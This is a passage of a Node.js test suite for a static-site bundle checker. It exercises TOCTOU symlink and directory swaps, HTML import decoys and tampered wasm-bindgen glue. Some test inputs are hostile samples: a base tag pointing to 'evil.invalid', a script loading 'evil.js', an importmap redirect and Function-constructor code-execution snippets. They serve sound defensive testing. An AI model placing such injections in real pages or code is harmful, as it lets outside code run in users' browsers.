  assert.equal(result.report.rootIdentityRevalidated, false);
  assert.ok(
    result.violations.some((violation) => violation.code === 'ERR_ROOT_CHANGED'),
    JSON.stringify(result.violations),
  );
  assert.ok(!result.report.files.some((file) => file.relativePath === 'outside-only.txt'));
  assert.equal(result.report.fileCount, 0);
});

test('root replacement by a different real directory after validateRoot is detected by identity', (t) => {
  const rootDir = tempDir(t, 'root-real-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages);
  writeValidPages(outside, { 'outside-only.txt': Buffer.from('outside') });
  const rootInfo = validateRoot(pages, rootDir);
  renameSync(pages, join(rootDir, 'original-pages'));
  renameSync(outside, pages);
  const result = checkStaticDirectoryPinned(rootInfo, {});
  assert.equal(result.withinLimit, false);
  assert.equal(result.report.rootIdentityRevalidated, false);
  assert.ok(result.violations.some((violation) => violation.code === 'ERR_ROOT_CHANGED'));
  assert.ok(!result.report.files.some((file) => file.relativePath === 'outside-only.txt'));
  assert.equal(result.report.fileCount, 0);
});

test('root swap during scan (symlink or real directory, before/after directory read) is detected without scanning outside files', (t) => {
  for (const hookName of ['onBeforeReadDirectory', 'onAfterReadDirectory']) {
    for (const replacementKind of ['symlink', 'real-directory']) {
      const rootDir = tempDir(t, `root-swap-${hookName}-${replacementKind}`);
      const pages = join(rootDir, 'pages');
      const outside = join(rootDir, 'outside');
      writeValidPages(pages);
      writeValidPages(outside, {
        'outside-only.txt': Buffer.from('outside-only-content'),
      });
      const rootInfo = validateRoot(pages, rootDir);
      const original = join(rootDir, 'original-pages');
      let swapped = false;
      const result = checkStaticDirectoryPinned(rootInfo, {
        hooks: {
          [hookName]: ({ relativePath }) => {
            if (relativePath === '.' && !swapped) {
              swapped = true;
              if (replacementKind === 'symlink') {
                renameSync(pages, original);
                symlinkSync(outside, pages);
              } else {
                // Replace the root pathname with a different real directory:
                // identity revalidation, not just symlink rejection, must catch it.
                renameSync(pages, original);
                renameSync(outside, pages);
              }
            }
          },
        },
      });
      assert.equal(swapped, true);
      assert.equal(result.withinLimit, false, `${hookName}/${replacementKind}`);
      assert.equal(result.report.withinLimit, false, `${hookName}/${replacementKind}`);
      assert.equal(result.report.rootIdentityRevalidated, false, `${hookName}/${replacementKind}`);
      assert.ok(
        result.violations.some((violation) => violation.code === 'ERR_ROOT_CHANGED'),
        `${hookName}/${replacementKind}: ${JSON.stringify(result.violations)}`,
      );
      assert.ok(!result.report.files.some((file) => file.relativePath === 'outside-only.txt'));
      assert.ok(!result.report.files.some((file) => file.relativePath.includes('outside-only')));
    }
  }
});

test('directory replacement during scan is detected', (t) => {
  const rootDir = tempDir(t, 'dir-swap');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages, { 'sub/keep.bin': Buffer.from('keep') });
  const outside = join(rootDir, 'outside-dir');
  mkdirSync(outside);
  writeFileSync(join(outside, 'outside-only.txt'), Buffer.from('outside-secret'));
  const rootInfo = validateRoot(pages, rootDir);
  let swapped = false;
  const result = checkStaticDirectoryPinned(rootInfo, {
    hooks: {
      onBeforeReadDirectory: ({ relativePath }) => {
        if (relativePath === 'sub' && !swapped) {
          swapped = true;
          renameSync(join(pages, 'sub'), join(rootDir, 'original-sub'));
          symlinkSync(outside, join(pages, 'sub'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.ok(
    result.violations.some(
      (violation) =>
        violation.code === 'ERR_DIR_CHANGED' && violation.relativePath === 'sub',
    ),
    JSON.stringify(result.violations),
  );
  assert.ok(!result.report.files.some((file) => file.relativePath.includes('outside-only')));
});

test('same-size in-place mutation during hashing is detected', (t) => {
  const rootDir = tempDir(t, 'mutate');
  const pages = join(rootDir, 'pages');
  const original = Buffer.alloc(64, 0x41);
  writeValidPages(pages, { 'payload.bin': original });
  const rootInfo = validateRoot(pages, rootDir);
  let mutated = false;
  const result = checkStaticDirectoryPinned(rootInfo, {
    hooks: {
      onBeforeFileRead: ({ relativePath }) => {
        if (relativePath === 'payload.bin' && !mutated) {
          mutated = true;
          // Same length, different bytes: without the post-read fstat
          // identity/size/mtime/ctime check a hash of either version could be
          // reported as final.
          writeFileSync(join(pages, 'payload.bin'), Buffer.alloc(64, 0x42));
        }
      },
    },
  });
  assert.equal(mutated, true);
  assert.equal(result.withinLimit, false);
  assert.ok(
    result.violations.some(
      (violation) =>
        violation.code === 'ERR_FILE_CHANGED' && violation.relativePath === 'payload.bin',
    ),
    JSON.stringify(result.violations),
  );
  const payload = result.report.files.find((file) => file.relativePath === 'payload.bin');
  assert.equal(payload.bytes, 64);
  assert.equal(payload.sha256, null);
});

test('HTML entry validation checks executable imports, not comments or strings', (t) => {
  const rootDir = tempDir(t, 'html-refs');
  const cases = [
    {
      name: 'comment-only-import',
      html: '<!-- import("./d2s_web.js") --><script type="module">await import("./not_the_glue.js");</script>',
      expect: /dynamic import\(\) specifier is not the required static glue path/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'js-comment-decoy',
      html: '<script type="module">// import("./d2s_web.js")\nawait import("./not_the_glue.js");</script>',
      expect: /ERR_HTML_JS_REF/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'string-only-decoy',
      html: '<script type="module">const s = "./d2s_web.js"; await import("./not_the_glue.js");</script>',
      expect: /ERR_HTML_JS_REF/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'no-import-at-all',
      html: '<script type="module">console.log("./d2s_web.js")</script>',
      expect: /no executable module import/,
    },
    {
      name: 'block-comment-only',
      html: '<script type="module">/* import("./d2s_web.js") */ console.log(1);</script>',
      expect: /no executable module import/,
    },
    {
      name: 'dynamic-nonliteral-import',
      html: '<script type="module">await import("./d2s_web.js"); await import(someName);</script>',
      expect: /not a static string literal/,
    },
    {
      name: 'extra-static-import',
      html: '<script type="module">import "./d2s_web.js"; import "./other_module.js";</script>',
      expect: /module script import specifier is not the required static glue path/,
      forbid: 'other_module.js',
    },
    {
      name: 'confirming-src',
      html: '<script src="./not_the_glue.js"></script>',
      expect: /not an ECMAScript module script|src is not the required static glue path/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'importmap',
      html: '<script type="importmap">{"imports":{"./d2s_web.js":"./not_the_glue.js"}}</script><script type="module">await import("./d2s_web.js");</script>',
      expect: /not an ECMAScript module script/,
      forbid: 'not_the_glue.js',
    },
    {
      name: 'unclosed-script',
      html: '<script type="module">await import("./d2s_web.js");',
      expect: /HTML did not parse cleanly|not valid ECMAScript module syntax/,
    },
    {
      name: 'style-rawtext-decoy',
      html: '<style>/* <script type="module">import("./d2s_web.js")</script> */</style>',
      expect: /no executable module import/,
    },
    {
      name: 'textarea-rcdata-decoy',
      html: '<textarea><script type="module">import("./d2s_web.js")</script></textarea>',
      expect: /no executable module import/,
    },
    {
      name: 'attribute-value-decoy',
      html: '<div data-x="<script type=\'module\'>import(\'./d2s_web.js\')</script>"></div>',
      expect: /no executable module import/,
    },
    {
      name: 'unclosed-comment-decoy',
      html: '<!-- <script type="module">import("./d2s_web.js")</script>',
      expect: /no executable module import/,
    },
    {
      name: 'slash-attribute-separator-src',
      html: '<script/src="./evil.js"></script><script type="module">import("./d2s_web.js")</script>',
      expect: /not an ECMAScript module script|src is not the required static glue path/,
      forbid: 'evil.js',
    },
    {
      name: 'template-rawtext-decoy',
      html: '<template><script type="module">import("./d2s_web.js")</script></template>',
      expect: /no executable module import/,
    },
    {
      name: 'iframe-rawtext-decoy',
      html: '<iframe><script type="module">import("./d2s_web.js")</script></iframe>',
      expect: /no executable module import/,
    },
  ];
  for (const testCase of cases) {
    const pages = join(rootDir, testCase.name);
    writeValidPages(pages, { 'index.html': Buffer.from(testCase.html) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_HTML_JS_REF\] "index\.html"/, testCase.name);
    assert.match(result.stderr, testCase.expect, testCase.name);
    if (testCase.forbid !== undefined) {
      assert.ok(!result.stderr.includes(testCase.forbid), `${testCase.name}: offending literal must not be echoed`);
    }
  }
});

test('pinned tracked index.html is accepted as the positive HTML entry control', (t) => {
  const rootDir = tempDir(t, 'pinned-html');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages, {
    'index.html': readFileSync(join(REPO_ROOT, 'apps', 'd2s-web', 'web', 'index.html')),
  });
  const reportPath = join(rootDir, 'pinned-html-report.json');
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(readFileSync(reportPath, 'utf8'));
  assert.equal(report.withinLimit, true);
  assert.equal(report.violations.length, 0);
});

test('glue and declarations must byte-match fresh pinned wasm-bindgen output', (t) => {
  const rootDir = tempDir(t, 'pinned-output');

  // Exact fixture bindgen output accepted with optional declarations.
  const okPages = join(rootDir, 'ok');
  writeValidPages(okPages, {
    'd2s_web.d.ts': VALID_DTS,
    'd2s_web_bg.wasm.d.ts': VALID_WASM_DTS,
  });
  let result = runCli(['--root', okPages]);
  assert.equal(result.status, 0, result.stderr);

  // Optional generated declarations may be absent.
  const noDts = join(rootDir, 'no-dts');
  writeValidPages(noDts);
  result = runCli(['--root', noDts]);
  assert.equal(result.status, 0, result.stderr);

  // Changed/unrecognized glue always fails exact pinned comparison, including
  // all counterexample classes found by earlier semantic reviews (the gate no
  // longer classifies JS expressions; non-identical bytes are rejected).
  const base = VALID_JS.toString('utf8');
  const glueVariants = [
    ['one-byte-change', base.replace('wasmUrl', 'wasmURL')],
    ['appended-comment', `${base}// appended\n`],
    ['subdir-wasm-url', 'const u = new URL("sub/d2s_web_bg.wasm", import.meta.url);\n'],
    ['decoy-wasm-url', 'const u = new URL("decoy_bg.wasm", import.meta.url);\n'],
    ['reflect-constructor', `const F=Reflect.get(Object,(0,"constructor")); F("return 1")();\n${base}`],
    ['computed-constructor-chain', `const run = ({})["constructor"]["constructor"]('return 1')();\n${base}`],
    ['dynamic-template-wasm', `const y=".wa"; const t=\`evil\${y}sm\`;\n${base}`],
    ['transitive-global-url', `const g=globalThis; const h=g; const U=h["URL"];\n${base}`],
    ['reflect-alias-assignment', `let R={}; R=Reflect; R.construct(class {},[]);\n${base}`],
    ['numeric-provenance-object', `const a={written:"evil."}; const s=a.written+"wasm";\n${base}`],
    ['unknown-function-expression', 'export default async function init() {}\n'],
  ];
  for (const [name, js] of glueVariants) {
    const pages = join(rootDir, `glue-${name}`);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(js) });
    result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_JS_NOT_PINNED_OUTPUT\] "d2s_web\.js"/, name);
    assert.ok(!result.stderr.includes('evil'), `${name}: must not echo glue contents`);
    assert.ok(!result.stderr.includes('constructor'), `${name}: must not echo glue contents`);
  }

  // Generated declaration files must match fresh output when present.
  for (const [name, override, expectName] of [
    ['dts-tampered', { 'd2s_web.d.ts': Buffer.from('// modified\n') }, 'd2s_web\\.d\\.ts'],
    ['wasm-dts-tampered', { 'd2s_web_bg.wasm.d.ts': Buffer.from('// modified\n') }, 'd2s_web_bg\\.wasm\\.d\\.ts'],
  ]) {
    const pages = join(rootDir, name);
    writeValidPages(pages, override);
    result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, new RegExp(`\\[ERR_TYPES_NOT_PINNED_OUTPUT\\] "${expectName}"`), name);
  }

  // Fresh comparison follows the pinned bindgen output, not a hardcoded hash:
  // an alternate fixture bindgen output is accepted when the artifact matches
  // it, and the previous fixture glue is then rejected.
  const altRef = join(rootDir, 'alt-ref');
  mkdirSync(altRef);
  const altGlue = Buffer.from('/* fake pinned bindgen reference v2 */\nexport default function init() {}\n');
  writeFileSync(join(altRef, 'd2s_web.js'), altGlue);
  writeFileSync(join(altRef, 'd2s_web.d.ts'), VALID_DTS);
  writeFileSync(join(altRef, 'd2s_web_bg.wasm.d.ts'), VALID_WASM_DTS);
  writeFileSync(join(altRef, 'd2s_web_bg.wasm'), VALID_WASM);
  const altPages = join(rootDir, 'alt-pages');
  writeValidPages(altPages, { 'd2s_web.js': altGlue });
  result = runCli(['--root', altPages], { env: { FAKE_BINDGEN_REF_DIR: altRef } });
  assert.equal(result.status, 0, result.stderr);
  const stalePages = join(rootDir, 'stale-pages');
  writeValidPages(stalePages);
  result = runCli(['--root', stalePages], { env: { FAKE_BINDGEN_REF_DIR: altRef } });
  assert.equal(result.status, 1);
  assert.match(result.stderr, /\[ERR_JS_NOT_PINNED_OUTPUT\]/);

  // Toolchain/provenance failures fail closed as typed tool errors (exit 2),
  // never falling back to a semantic allow-list or path-only check.
  const goodPages = join(rootDir, 'toolchain');
  writeValidPages(goodPages);
  for (const [name, env, expect] of [
    ['missing-raw-wasm', { D2S_RAW_WASM: join(rootDir, 'does-not-exist.wasm') }, /ERR_PINNED_TOOLCHAIN/],
    ['wrong-version', { FAKE_BINDGEN_VERSION: 'wasm-bindgen 0.2.131' }, /ERR_PINNED_TOOLCHAIN/],
    ['missing-bindgen', { D2S_BINDGEN: join(rootDir, 'missing-bindgen') }, /ERR_PINNED_TOOLCHAIN/],
    ['bindgen-failure', { FAKE_BINDGEN_FAIL: '1' }, /ERR_PINNED_TOOLCHAIN/],
  ]) {
    result = runCli(['--root', goodPages], { env });
    assert.equal(result.status, 2, `${name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, expect, name);
    assert.ok(!result.stderr.includes(rootDir), `${name}: must not echo private paths`);
  }
});

test('real published bundle passes against fresh pinned wasm-bindgen output when available', (t) => {
  const rawWasm = join(REPO_ROOT, 'target', 'wasm32-unknown-unknown', 'release', 'd2s_web.wasm');
  const realPages = join(REPO_ROOT, 'artifacts', 'pages');
  const bindgen = spawnSync('wasm-bindgen', ['--version'], { encoding: 'utf8' });
  if (
    !existsSync(rawWasm) ||
    !existsSync(join(realPages, 'd2s_web.js')) ||
    bindgen.status !== 0 ||
    String(bindgen.stdout ?? '').trim() !== 'wasm-bindgen 0.2.130'
  ) {
    t.skip('real raw cargo wasm / wasm-bindgen 0.2.130 / artifacts/pages are not present in this checkout');
    return;
  }
  const result = runCli(['--root', realPages], {
    env: {
      D2S_RAW_WASM: rawWasm,
      D2S_BINDGEN: 'wasm-bindgen',
    },
  });
  assert.equal(result.status, 0, `${result.stdout}\n${result.stderr}`);
  assert.ok(result.stdout.includes('withinLimit: true'));
});

test('nested real-directory replacement during onAfterReadDirectory is rejected without scanning outside', (t) => {
  const rootDir = tempDir(t, 'nested-real-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages, { 'sub/keep.bin': Buffer.from('keep') });
  mkdirSync(outside);
  writeFileSync(join(outside, 'outside-only.txt'), Buffer.from('outside-only-content'));
  const rootInfo = validateRoot(pages, rootDir);
  let swapped = false;
  const result = checkStaticDirectoryPinned(rootInfo, {
    hooks: {
      onAfterReadDirectory: ({ relativePath }) => {
        if (relativePath === '.' && !swapped) {
          swapped = true;
          renameSync(join(pages, 'sub'), join(rootDir, 'original-sub'));
          renameSync(outside, join(pages, 'sub'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.equal(result.report.withinLimit, false);
  assert.ok(
    result.violations.some(
      (violation) => violation.code === 'ERR_DIR_CHANGED' && violation.relativePath === 'sub',
    ),
    JSON.stringify(result.violations),
  );
  assert.ok(!result.report.files.some((file) => file.relativePath.includes('outside-only')));
  assert.ok(!result.report.files.some((file) => file.relativePath.startsWith('sub/')));
});

test('nested directory content swap before its own readdir hook is rejected', (t) => {
  const rootDir = tempDir(t, 'nested-before-readdir-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages, { 'sub/keep.bin': Buffer.from('keep') });
  mkdirSync(outside);
  writeFileSync(join(outside, 'outside-only.txt'), Buffer.from('outside-only-content'));
  const rootInfo = validateRoot(pages, rootDir);
  let swapped = false;
  const result = checkStaticDirectoryPinned(rootInfo, {
    hooks: {
      onBeforeReadDirectory: ({ relativePath }) => {
        if (relativePath === 'sub' && !swapped) {
          swapped = true;
          renameSync(join(pages, 'sub'), join(rootDir, 'original-sub'));
          renameSync(outside, join(pages, 'sub'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.ok(
    result.violations.some(
      (violation) => violation.code === 'ERR_DIR_CHANGED' && violation.relativePath === 'sub',
    ),
    JSON.stringify(result.violations),
  );
  assert.ok(!result.report.files.some((file) => file.relativePath.includes('outside-only')));
});


test('HTML rawtext/attribute/comment decoys are ignored while a real executable import still passes structurally', async () => {
  const parsers = await loadParsers();
  const html = [
    '<!-- <script type="module">import("./d2s_web.js")</script> -->',
    '<style>/* <script type="module">import("./d2s_web.js")</script> */</style>',
    '<textarea><script type="module">import("./d2s_web.js")</script></textarea>',
    '<div data-x="<script type=\'module\'>import(\'./d2s_web.js\')</script>"></div>',
    '<template><script type="module">import("./not_the_glue.js")</script></template>',
    '<iframe><script>import("./not_the_glue.js")</script></iframe>',
    '<script type="module">await import("./d2s_web.js");</script>',
  ].join('\n');
  const result = validateHtmlEntry(html, parsers);
  assert.deepEqual(result.violations, []);
});

test('onAfterFileRead root symlink replacement never reads or reports outside secret hashes', (t) => {
  const rootDir = tempDir(t, 'after-read-root-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages, {
    'a.bin': Buffer.from('inside-a'),
    'b.bin': Buffer.from('inside-b'),
  });
  writeValidPages(outside, {
    'b.bin': Buffer.from('OUTSIDE-SECRET-BYTES'),
    'outside-only.txt': Buffer.from('OUTSIDE-ONLY'),
  });
  const outsideSecretSha = sha256(Buffer.from('OUTSIDE-SECRET-BYTES'));
  const rootInfo = validateRoot(pages, rootDir);
  const original = join(rootDir, 'original-pages');
  let swapped = false;
  const result = checkStaticDirectoryPinned(rootInfo, {
    hooks: {
      onAfterFileRead: ({ relativePath }) => {
        if (relativePath === 'a.bin' && !swapped) {
          swapped = true;
          renameSync(pages, original);
          symlinkSync(outside, pages);
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.ok(result.violations.some((v) => v.code === 'ERR_ROOT_CHANGED'), JSON.stringify(result.violations));
  assert.ok(!result.report.files.some((f) => f.relativePath === 'b.bin'));
  const serialized = JSON.stringify(result.report);
  assert.ok(!serialized.includes(outsideSecretSha), 'outside secret sha must never appear in report');
  assert.ok(!serialized.includes('OUTSIDE-SECRET-BYTES'));
  // The already-read inside file must not report a hash after the detected swap.
  const aEntry = result.report.files.find((f) => f.relativePath === 'a.bin');
  assert.ok(aEntry === undefined || aEntry.sha256 === null);
});

test('onAfterFileRead nested directory replacement never reads or reports outside secret hashes', (t) => {
  const rootDir = tempDir(t, 'after-read-nested-swap');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages, {
    'sub/a.bin': Buffer.from('inside-a'),
    'sub/b.bin': Buffer.from('inside-b'),
  });
  mkdirSync(outside);
  writeFileSync(join(outside, 'b.bin'), Buffer.from('OUTSIDE-NESTED-SECRET'));
  const outsideSecretSha = sha256(Buffer.from('OUTSIDE-NESTED-SECRET'));
  const rootInfo = validateRoot(pages, rootDir);
  let swapped = false;
  const result = checkStaticDirectoryPinned(rootInfo, {
    hooks: {
      onAfterFileRead: ({ relativePath }) => {
        if (relativePath === 'sub/a.bin' && !swapped) {
          swapped = true;
          renameSync(join(pages, 'sub'), join(rootDir, 'original-sub'));
          symlinkSync(outside, join(pages, 'sub'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.ok(
    result.violations.some((v) => v.code === 'ERR_DIR_CHANGED' || v.code === 'ERR_ROOT_CHANGED'),
    JSON.stringify(result.violations),
  );
  const serialized = JSON.stringify(result.report);
  assert.ok(!serialized.includes(outsideSecretSha));
  assert.ok(!serialized.includes('OUTSIDE-NESTED-SECRET'));
  assert.ok(!result.report.files.some((f) => f.relativePath === 'sub/b.bin'));
});

test('validateRoot detects pathname swap between initial lstat and realpath resolution', (t) => {
  const rootDir = tempDir(t, 'validate-root-race');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages);
  writeValidPages(outside, { 'outside-only.txt': Buffer.from('outside') });
  let swapped = false;
  assert.throws(
    () =>
      validateRoot(pages, rootDir, {
        afterInitialLstat: () => {
          swapped = true;
          renameSync(pages, join(rootDir, 'original-pages'));
          symlinkSync(outside, pages);
        },
      }),
    /ERR_ROOT_CHANGED|root identity changed/,
  );
  assert.equal(swapped, true);
});

test('validateRoot detects real-directory replacement after realpath resolution', (t) => {
  const rootDir = tempDir(t, 'validate-root-race-real');
  const pages = join(rootDir, 'pages');
  const outside = join(rootDir, 'outside');
  writeValidPages(pages);
  writeValidPages(outside, { 'outside-only.txt': Buffer.from('outside') });
  let swapped = false;
  assert.throws(
    () =>
      validateRoot(pages, rootDir, {
        afterRealpath: () => {
          swapped = true;
          renameSync(pages, join(rootDir, 'original-pages'));
          renameSync(outside, pages);
        },
      }),
    /ERR_ROOT_CHANGED|opened root identity does not match/,
  );
  assert.equal(swapped, true);
});


test('unsupported Python/dir_fd platform fails typed with no path-based fallback', (t) => {
  const rootDir = tempDir(t, 'platform-preflight');
  const pages = join(rootDir, 'pages');
  writeValidPages(pages);
  const result = runCli(['--root', pages], { env: { ...process.env, D2S_PYTHON: '/bin/false' } });
  assert.equal(result.status, 2);
  assert.match(result.stderr, /\[ERR_PLATFORM\]/);
  assert.ok(!result.stderr.includes('descriptor-relative'));
});

// ---------------------------------------------------------------------------
// Kimi 7 + DeepSeek additional regression cases (maintained parsers, dir_fd).
// ---------------------------------------------------------------------------

import { DirFdBroker, validateBrokerResponse } from './fsdirfd.mjs';
import { writeJsonReport } from './check-size.mjs';

test('standalone writeJsonReport pins parent dir_fd and rejects parent replacement without outside writes', (t) => {
  const base = tempDir(t, 'report-parent-pin');
  const parent = join(base, 'reports');
  const moved = join(base, 'reports-moved');
  const outside = join(base, 'outside');
  mkdirSync(parent);
  mkdirSync(outside);
  const rootDir = join(base, 'root');
  writeValidPages(rootDir);
  let swapped = false;
  assert.throws(
    () =>
      writeJsonReport('./report.json', parent, rootDir, { withinLimit: false, files: [] }, {
        hooks: {
          afterParentOpened: () => {
            swapped = true;
            renameSync(parent, moved);
            symlinkSync(outside, parent);
          },
        },
      }),
    /ERR_JSON_PATH|parent directory path identity changed/,
  );
  assert.equal(swapped, true);
  assert.deepEqual(readdirSync(outside), []);
  assert.equal(existsSync(join(moved, 'report.json')), false);
  assert.equal(lstatSync(parent).isSymbolicLink(), true);
});

test('HTML structural validation uses parse5; modified HTML fails exact pinned-source equality', async (t) => {
  const parsers = await loadParsers();
  const trackedHtml = readFileSync(join(REPO_ROOT, 'apps', 'd2s-web', 'web', 'index.html'));
  const trackedText = trackedHtml.toString('utf8');
  assert.deepEqual(validateHtmlEntry(trackedText, parsers).violations, []);

  const structuralCases = [
    ['classic-script', '<script>console.log(1)</script>'],
    ['nomodule', '<script type="module" nomodule>import("./d2s_web.js")</script>'],
    ['nbsp-type', '<script type="\u00a0module">import("./d2s_web.js")</script>'],
    ['base', '<base href="https://evil.invalid/"><script type="module">import("./d2s_web.js")</script>'],
    ['foreign-svg', '<svg></svg><script type="module">import("./d2s_web.js")</script>'],
    ['importmap', '<script type="importmap">{}</script><script type="module">import("./d2s_web.js")</script>'],
    ['duplicate-attrs', '<script type="module" type="module">import("./d2s_web.js")</script>'],
    ['wrong-import', '<script type="module">import("./other.js")</script>'],
    ['nonliteral-import', '<script type="module">import(name)</script>'],
    ['inline-no-import', '<script type="module">console.log(1)</script>'],
    ['template-decoy', '<template><script type="module">import("./d2s_web.js")</script></template>'],
    ['style-decoy', '<style>/* <script type="module">import("./d2s_web.js")</script> */</style>'],
    ['textarea-decoy', '<textarea><script type="module">import("./d2s_web.js")</script></textarea>'],
    ['unclosed-script', '<script type="module">await import("./d2s_web.js");'],
  ];
  for (const [name, html] of structuralCases) {
    const result = validateHtmlEntry(html, parsers);
    assert.ok(result.violations.length > 0, `${name}: expected structural violations`);
    assert.ok(
      result.violations.every((violation) => violation.code === 'ERR_HTML_JS_REF'),
      `${name}: ${JSON.stringify(result.violations)}`,
    );
  }

  const rootDir = tempDir(t, 'html-pinned-source');
  // A syntactically valid but changed bootstrap (extra comment) is rejected by
  // exact pinned-source equality without any JavaScript semantic classifier.
  const plausible = join(rootDir, 'plausible');
  writeValidPages(plausible, { 'index.html': Buffer.from(`${trackedText}\n<!-- extra -->\n`) });
  let cli = runCli(['--root', plausible]);
  assert.equal(cli.status, 1, `${cli.stdout}\n${cli.stderr}`);
  assert.match(cli.stderr, /\[ERR_HTML_NOT_PINNED_SOURCE\] "index\.html"/);

  // A structurally invalid bootstrap gets both the parse5 structural violation
  // and the exact source mismatch.
  const structural = join(rootDir, 'structural');
  writeValidPages(structural, {
    'index.html': Buffer.from(trackedText.replace('</body>', '<script src="./evil.js"></script></body>')),
  });
  cli = runCli(['--root', structural]);
  assert.equal(cli.status, 1, `${cli.stdout}\n${cli.stderr}`);
  assert.match(cli.stderr, /\[ERR_HTML_JS_REF\] "index\.html"/);
  assert.match(cli.stderr, /\[ERR_HTML_NOT_PINNED_SOURCE\]/);
});

test('diagnostics and JSON report do not echo offending private paths or specifiers', (t) => {
  const rootDir = tempDir(t, 'redaction');
  const pages = join(rootDir, 'pages');
  const reportPath = join(rootDir, 'redaction-report.json');
  writeValidPages(pages, {
    'd2s_web.js': Buffer.from(
      'const good = new URL("d2s_web_bg.wasm", import.meta.url); const bad = new URL("/Users/smurf/private-pack-secret/decoy.wasm", import.meta.url);',
    ),
  });
  const result = runCli(['--root', pages, '--json', reportPath]);
  assert.equal(result.status, 1);
  const reportText = readFileSync(reportPath, 'utf8');
  for (const text of [result.stdout, result.stderr, reportText]) {
    assert.ok(!text.includes('/Users/smurf'), 'absolute private path must not be echoed');
    assert.ok(!text.includes('private-pack-secret'), 'private path segment must not be echoed');
    assert.ok(!text.includes('decoy.wasm'), 'offending specifier must not be echoed');
  }
  const report = JSON.parse(reportText);
  assert.equal(report.withinLimit, false);
  assert.ok(report.violations.some((v) => v.code === 'ERR_JS_NOT_PINNED_OUTPUT'));
});

test('ancestor directory replacement during scan is detected by ancestor identity chain', (t) => {
  const base = tempDir(t, 'ancestor-swap');
  const wrap = join(base, 'wrap');
  const pages = join(wrap, 'pages');
  const movedWrap = join(base, 'wrap-moved');
  mkdirSync(wrap, { recursive: true });
  writeValidPages(pages);
  const rootInfo = validateRoot(pages, base);
  let swapped = false;
  const result = checkStaticDirectoryPinned(rootInfo, {
    hooks: {
      onBeforeReadDirectory: ({ relativePath }) => {
        if (relativePath === '.' && !swapped) {
          swapped = true;
          renameSync(wrap, movedWrap);
          symlinkSync(movedWrap, wrap);
          writeFileSync(join(movedWrap, 'pages', 'secret-after-swap.txt'), Buffer.from('secret-after-swap'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.equal(result.report.rootIdentityRevalidated, false);
  assert.ok(result.violations.some((v) => v.code === 'ERR_ROOT_CHANGED'), JSON.stringify(result.violations));
  assert.ok(!result.report.files.some((f) => f.relativePath === 'secret-after-swap.txt'));
});

test('final root revalidation hook swap is detected after final check', (t) => {
  const base = tempDir(t, 'final-hook-swap');
  const pages = join(base, 'pages');
  const outside = join(base, 'outside');
  writeValidPages(pages);
  writeValidPages(outside, { 'outside-only.txt': Buffer.from('outside') });
  const rootInfo = validateRoot(pages, base);
  let swapped = false;
  const result = checkStaticDirectoryPinned(rootInfo, {
    hooks: {
      onAfterRootFinalRevalidation: () => {
        if (!swapped) {
          swapped = true;
          renameSync(pages, join(base, 'original-pages'));
          symlinkSync(outside, pages);
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.equal(result.report.rootIdentityRevalidated, false);
  assert.ok(result.violations.some((v) => v.code === 'ERR_ROOT_CHANGED'), JSON.stringify(result.violations));
});

test('broker rejects FIFO file swap without blocking and handles malformed JSON as typed errors', (t) => {
  if (process.platform === 'win32') {
    t.skip('mkfifo is not available on Windows');
    return;
  }
  const dir = tempDir(t, 'broker-fifo');
  writeFileSync(join(dir, 'a.bin'), Buffer.from('inside'));
  const broker = new DirFdBroker();
  try {
    const opened = broker.openRoot(dir);
    const snapshot = broker.snapshotDir(opened.handle);
    const entry = snapshot.find((item) => item.nameBuf.toString() === 'a.bin');
    unlinkSync(join(dir, 'a.bin'));
    const mk = spawnSync('mkfifo', [join(dir, 'a.bin')], { encoding: 'utf8' });
    if (mk.status !== 0) {
      t.skip(`mkfifo unavailable: ${mk.error ?? mk.stderr}`);
      return;
    }
    const started = Date.now();
    let result = null;
    let failure = null;
    try {
      const results = broker.hashFiles(opened.handle, [{ ...entry, wantText: false, wantHead: false }], HARD_CAP_BYTES);
      result = results[0];
    } catch (error) {
      failure = error;
    }
    const elapsed = Date.now() - started;
    assert.ok(elapsed < 5000, `FIFO swap must not block (took ${elapsed}ms)`);
    assert.ok(failure !== null || result.ok === false, 'FIFO must be rejected');
    const code = failure?.code ?? result?.code;
    assert.match(String(code), /ERR_NON_REGULAR|ERR_ENTRY_CHANGED|ERR_OPEN|ERR_FILE_CHANGED/);
    broker.closeHandle(opened.handle);
  } finally {
    broker.close();
  }

  assert.equal(validateBrokerResponse(null), false);
  assert.equal(validateBrokerResponse([]), false);
  assert.equal(validateBrokerResponse(123), false);
  assert.equal(validateBrokerResponse('abc'), false);
